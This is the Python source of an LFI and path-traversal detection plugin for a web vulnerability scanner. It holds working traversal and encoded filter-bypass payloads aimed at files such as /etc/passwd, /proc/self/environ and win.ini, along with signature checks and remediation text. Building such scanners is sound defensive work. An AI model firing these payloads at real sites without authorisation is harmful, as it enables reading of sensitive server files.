"""
LFI (Local File Inclusion) Detection Plugin

This plugin detects Local File Inclusion vulnerabilities where attackers can read
local files from the server through path traversal or file inclusion.
"""

import logging
import re
from typing import Dict, List, Any, Optional
from urllib.parse import urljoin, parse_qs, urlparse, quote, urlencode

try:
    import requests
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

from scanner.scan_plugins.base_scan_plugin import BaseScanPlugin, VulnerabilityFinding
from scanner.scan_plugins.vpoc_mixin import VPoCDetectorMixin


logger = logging.getLogger(__name__)


class LFIDetectorPlugin(VPoCDetectorMixin, BaseScanPlugin):
    """
    LFI vulnerability detection plugin.
    
    Detects Local File Inclusion vulnerabilities through:
    - Path traversal testing
    - Common file reading attempts
    - Filter bypass techniques
    - Null byte injection (when applicable)
    """
    
    # Common files to test on different systems
    TEST_FILES = {
        'linux': [
            '/etc/passwd',
            '/etc/hosts',
            '/etc/group',
            '/etc/issue',
            '/etc/hostname',
            '/proc/self/environ',
            '/proc/version',
            '/var/log/apache2/access.log',
        ],
        'windows': [
            'C:\\Windows\\System32\\drivers\\etc\\hosts',
            'C:\\Windows\\win.ini',
            'C:\\boot.ini',
            'C:\\Windows\\System32\\license.rtf',
        ]
    }
    
    # Path traversal sequences
    TRAVERSAL_SEQUENCES = [
        '../',
        '..\\',
        '..../',
        '....\\',
        '..%2f',
        '..%5c',
        '%2e%2e/',
        '%2e%2e\\',
    ]
    
    # Signatures that indicate successful file read
    FILE_SIGNATURES = {
        'passwd': [r'(?m)^root:[x*]:0:0:[^:\n]*:/root:'],
        'hosts': [r'(?m)^127\.0\.0\.1\s+localhost\b',
                  r'(?m)^::1\s+.*localhost'],
        'group': [r'(?m)^root:x:0:', r'(?m)^daemon:x:\d+:'],
        'win.ini': [r'\[fonts\]', r'; for 16-bit app support'],
        'boot.ini': [r'\[boot loader\]'],
    }
    
    @property
    def plugin_id(self) -> str:
        return 'lfi_detector'
    
    @property
    def name(self) -> str:
        return 'LFI Vulnerability Detector'
    
    @property
    def description(self) -> str:
        return 'Detects Local File Inclusion (LFI) vulnerabilities including path traversal'
    
    @property
    def version(self) -> str:
        return '2.0.0'
    
    @property
    def vulnerability_types(self) -> List[str]:
        return ['lfi']
    
    def scan(self, url: str, config: Optional[Dict[str, Any]] = None) -> List[VulnerabilityFinding]:
        """
        Scan for LFI vulnerabilities.
        
        Args:
            url: Target URL to scan
            config: Configuration dictionary
        
        Returns:
            List of vulnerability findings
        """
        if not HAS_REQUESTS:
            logger.warning("requests library not available")
            return []
        
        config = config or self.get_default_config()
        findings = []
        
        try:
            verify_ssl = config.get('verify_ssl', False)
            timeout = config.get('timeout', 10)
            try:
                self._baseline_text = requests.get(
                    url, timeout=timeout, verify=verify_ssl).text
            except Exception:
                self._baseline_text = ''

            # Test for path traversal
            if config.get('test_path_traversal', True):
                traversal_findings = self._test_path_traversal(url, verify_ssl, timeout)
                findings.extend(traversal_findings)
            
            # Test for direct file inclusion
            if config.get('test_direct_inclusion', True):
                direct_findings = self._test_direct_inclusion(url, verify_ssl, timeout)
                findings.extend(direct_findings)
            
            # Test for filter bypass
            if config.get('test_filter_bypass', True):
                bypass_findings = self._test_filter_bypass(url, verify_ssl, timeout)
                findings.extend(bypass_findings)

            # Test with ProjectDiscovery nuclei-templates DAST payloads
            if config.get('test_pd_payloads', True) and not findings:
                pd_findings = self._test_pd_payloads(
                    url, verify_ssl, timeout,
                    limit=config.get('pd_payload_limit', 40))
                findings.extend(pd_findings)
            
            logger.info(f"LFI scan of {url} found {len(findings)} potential vulnerability(ies)")
            
        except requests.RequestException as e:
            logger.error(f"Error scanning {url} for LFI: {e}")
        except Exception as e:
            logger.error(f"Unexpected error during LFI scan of {url}: {e}")
        

        # Adaptive learning: record failure if no findings
        if not findings and hasattr(self, '_adaptive_learner') and self._adaptive_learner:
            self.learn_from_failure(payload='', response=None, target_url=url)
        return findings
    
    def _test_path_traversal(self, url: str, verify_ssl: bool, timeout: int) -> List[VulnerabilityFinding]:
        """Test for path traversal vulnerabilities."""
        findings = []
        
        try:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if not params:
                return findings
            
            # Test each parameter
            for param_name in params.keys():
                # Try Linux files
                for target_file in self.TEST_FILES['linux'][:3]:  # Test first 3
                    # Build traversal payload
                    for depth in range(1, 6):  # Try different depths
                        # Remove leading slash for traversal (only first one if present)
                        file_path = target_file[1:] if target_file.startswith('/') else target_file
                        payload = '../' * depth + file_path
                        
                        test_params = params.copy()
                        test_params[param_name] = [payload]
                        
                        try:
                            response = requests.get(
                                f"{parsed.scheme}://{parsed.netloc}{parsed.path}",
                                params=test_params,
                                timeout=timeout,
                                verify=verify_ssl
                            )
                            
                            # Check for file signatures
                            if self._check_file_signatures(response.text, target_file):
                                finding = VulnerabilityFinding(
                                    vulnerability_type='lfi',
                                    severity='high',
                                    url=url,
                                    description=f'Path traversal vulnerability detected in parameter "{param_name}"',
                                    evidence=f'Successfully read file: {target_file} using payload: {payload}',
                                    remediation='Use whitelist validation for file paths, avoid user input in file operations, use absolute paths, and implement proper access controls.',
                                    parameter=param_name,
                                    confidence=0.95, verified=True,
                                    cwe_id='CWE-22'  # Path Traversal
                                )
                                self._attach_vpoc(finding, response, payload, 0.9, reproduction_steps="1. Send GET request with path traversal payload\n2. Observe file content in response")
                                findings.append(finding)
                                logger.info(f"Found path traversal in {param_name}")
                                return findings  # Found one, no need to continue
                        except Exception as e:
                            logger.debug(f"Error testing path traversal: {e}")
                
                # Try Windows files
                for target_file in self.TEST_FILES['windows'][:2]:
                    payload = target_file
                    
                    test_params = params.copy()
                    test_params[param_name] = [payload]
                    
                    try:
                        response = requests.get(
                            f"{parsed.scheme}://{parsed.netloc}{parsed.path}",
                            params=test_params,
                            timeout=timeout,
                            verify=verify_ssl
                        )
                        
                        if self._check_file_signatures(response.text, target_file):
                            finding = VulnerabilityFinding(
                                vulnerability_type='lfi',
                                severity='high',
                                url=url,
                                description=f'Local file inclusion vulnerability detected in parameter "{param_name}"',
                                evidence=f'Successfully read file: {target_file}',
                                remediation='Use whitelist validation for file paths, avoid user input in file operations, and implement proper access controls.',
                                parameter=param_name,
                                confidence=0.9,
                                cwe_id='CWE-22'
                            )
                            self._attach_vpoc(finding, response, payload, 0.9, reproduction_steps="1. Send GET request with path traversal payload\n2. Observe file content in response")
                            findings.append(finding)
                            logger.info(f"Found LFI in {param_name}")
                            return findings
                    except Exception as e:
                        logger.debug(f"Error testing Windows file: {e}")
        
        except Exception as e:
            logger.error(f"Error in path traversal testing: {e}")
        
        return findings
    
    def _test_direct_inclusion(self, url: str, verify_ssl: bool, timeout: int) -> List[VulnerabilityFinding]:
        """Test for direct file inclusion without traversal."""
        findings = []
        
        try:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if not params:
                return findings
            
            for param_name in params.keys():
                # Test direct paths
                for target_file in ['/etc/passwd', '/etc/hosts']:
                    test_params = params.copy()
                    test_params[param_name] = [target_file]
                    
                    try:
                        response = requests.get(
                            f"{parsed.scheme}://{parsed.netloc}{parsed.path}",
                            params=test_params,
                            timeout=timeout,
                            verify=verify_ssl
                        )
                        
                        if self._check_file_signatures(response.text, target_file):
                            finding = VulnerabilityFinding(
                                vulnerability_type='lfi',
                                severity='high',
                                url=url,
                                description=f'Direct file inclusion vulnerability in parameter "{param_name}"',
                                evidence=f'Successfully read file: {target_file}',
                                remediation='Never use user input directly in file paths. Use indirect references and whitelist validation.',
                                parameter=param_name,
                                confidence=0.95,
                                cwe_id='CWE-73'  # External Control of File Name or Path
                            )
                            self._attach_vpoc(finding, response, target_file, 0.95, reproduction_steps="1. Send GET request with path traversal payload\n2. Observe file content in response")
                            findings.append(finding)
                            logger.info(f"Found direct file inclusion in {param_name}")
                            return findings
                    except Exception as e:
                        logger.debug(f"Error testing direct inclusion: {e}")
        
        except Exception as e:
            logger.error(f"Error in direct inclusion testing: {e}")
        
        return findings
    
    def _test_filter_bypass(self, url: str, verify_ssl: bool, timeout: int) -> List[VulnerabilityFinding]:
        """Test for filter bypass techniques."""
        findings = []
        
        try:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if not params:
                return findings
            
            # Filter bypass techniques
            bypass_payloads = [
                '....//....//....//etc/passwd',
                '....\\\\....\\\\....\\\\windows\\win.ini',
                '..%252f..%252f..%252fetc%252fpasswd',
                '/%2e%2e/%2e%2e/%2e%2e/etc/passwd',
            ]
            
            for param_name in params.keys():
                for payload in bypass_payloads[:2]:  # Test a couple
                    test_params = params.copy()
                    test_params[param_name] = [payload]
                    
                    try:
                        response = requests.get(
                            f"{parsed.scheme}://{parsed.netloc}{parsed.path}",
                            params=test_params,
                            timeout=timeout,
                            verify=verify_ssl
                        )
                        
                        # Check for passwd or win.ini
                        if (re.search(r'root:[x*]:0:0:|\[fonts\]', response.text)
                                and not re.search(r'root:[x*]:0:0:|\[fonts\]',
                                                  getattr(self, '_baseline_text', ''))):
                            finding = VulnerabilityFinding(
                                vulnerability_type='lfi',
                                severity='high',
                                url=url,
                                description=f'Filter bypass LFI vulnerability in parameter "{param_name}"',
                                evidence=f'Bypassed filters using payload: {payload}',
                                remediation='Implement robust input validation that cannot be bypassed with encoding or traversal sequences.',
                                parameter=param_name,
                                confidence=0.85,
                                cwe_id='CWE-22'
                            )
                            self._attach_vpoc(finding, response, payload, 0.85, reproduction_steps="1. Send GET request with path traversal payload\n2. Observe file content in response")
                            findings.append(finding)
                            logger.info(f"Found filter bypass LFI in {param_name}")
                            return findings
                    except Exception as e:
                        logger.debug(f"Error testing filter bypass: {e}")
        
        except Exception as e:
            logger.error(f"Error in filter bypass testing: {e}")
        
        return findings
    

    # Strong signatures only: PD payloads do not declare their target file,
    # and weak markers (localhost, 127.0.0.1) false-positive on normal pages.
    _PD_SIGNATURES = [
        r'root:[x*]:0:0:',
        r'\[fonts\]',
        r'\[extensions\]',
        r'; for 16-bit app support',
        r'boot loader',
    ]

    def _test_pd_payloads(self, url, verify_ssl, timeout, limit=40):
        """Test with nuclei-templates DAST LFI payloads (encoded variants,
        wrappers, null byte) that the generated traversal loop does not cover."""
        findings = []
        try:
            from scanner.plugins.pd_payloads import get_pd_payloads
        except ImportError:
            return findings
        payloads = get_pd_payloads('lfi')
        if not payloads:
            return findings
        # Prefer payloads targeting files we can verify strongly.
        payloads.sort(key=lambda x: 0 if ('passwd' in x or 'win.ini' in x) else 1)
        payloads = payloads[:limit]

        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        if not params:
            return findings
        base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

        for param_name in params:
            for payload in payloads:
                others = {k: v for k, v in params.items() if k != param_name}
                qs = urlencode(others, doseq=True)
                qs += ('&' if qs else '') + f"{param_name}={quote(payload, safe='%/._-')}"
                try:
                    response = requests.get(f"{base}?{qs}", timeout=timeout,
                                            verify=verify_ssl)
                except Exception as e:
                    logger.debug(f"Error testing PD LFI payload: {e}")
                    continue
                if any(re.search(sig, response.text, re.IGNORECASE)
                       and not re.search(sig, getattr(self, '_baseline_text', ''),
                                         re.IGNORECASE)
                       for sig in self._PD_SIGNATURES):
                    finding = VulnerabilityFinding(
                        vulnerability_type='lfi',
                        severity='high',
                        url=url,
                        description=f'Path traversal vulnerability detected in parameter "{param_name}" (nuclei-templates payload)',
                        evidence=f'Successfully read file using payload: {payload}',
                        remediation='Use whitelist validation for file paths, avoid user input in file operations, use absolute paths, and implement proper access controls.',
                        parameter=param_name,
                        confidence=0.9,
                        cwe_id='CWE-22'
                    )
                    self._attach_vpoc(finding, response, payload, 0.9, reproduction_steps="1. Send GET request with path traversal payload\n2. Observe file content in response")
                    findings.append(finding)
                    logger.info(f"Found LFI via PD payload in {param_name}")
                    return findings
        return findings

    def _check_file_signatures(self, response_text: str, target_file: str) -> bool:
        """Check if response contains signatures of the target file."""
        # Get file basename for signature lookup
        file_key = target_file.split('/')[-1].split('\\')[-1]
        
        # Look for exact file matches
        if file_key in self.FILE_SIGNATURES:
            patterns = self.FILE_SIGNATURES[file_key]
        else:
            # Look for partial matches
            for key, patterns in self.FILE_SIGNATURES.items():
                if key in file_key or file_key in key:
                    break
            else:
                return False
        
        baseline = getattr(self, '_baseline_text', '')
        for pattern in patterns:
            if (re.search(pattern, response_text, re.IGNORECASE)
                    and not re.search(pattern, baseline, re.IGNORECASE)):
                return True
        return False
    
    def get_default_config(self) -> Dict[str, Any]:
        """Return default configuration for LFI scanning."""
        return {
            'verify_ssl': False,
            'timeout': 10,
            'test_path_traversal': True,
            'test_direct_inclusion': True,
            'test_filter_bypass': True,
            'common_files': ['/etc/passwd', '/etc/hosts', 'C:\\Windows\\win.ini'],
        }
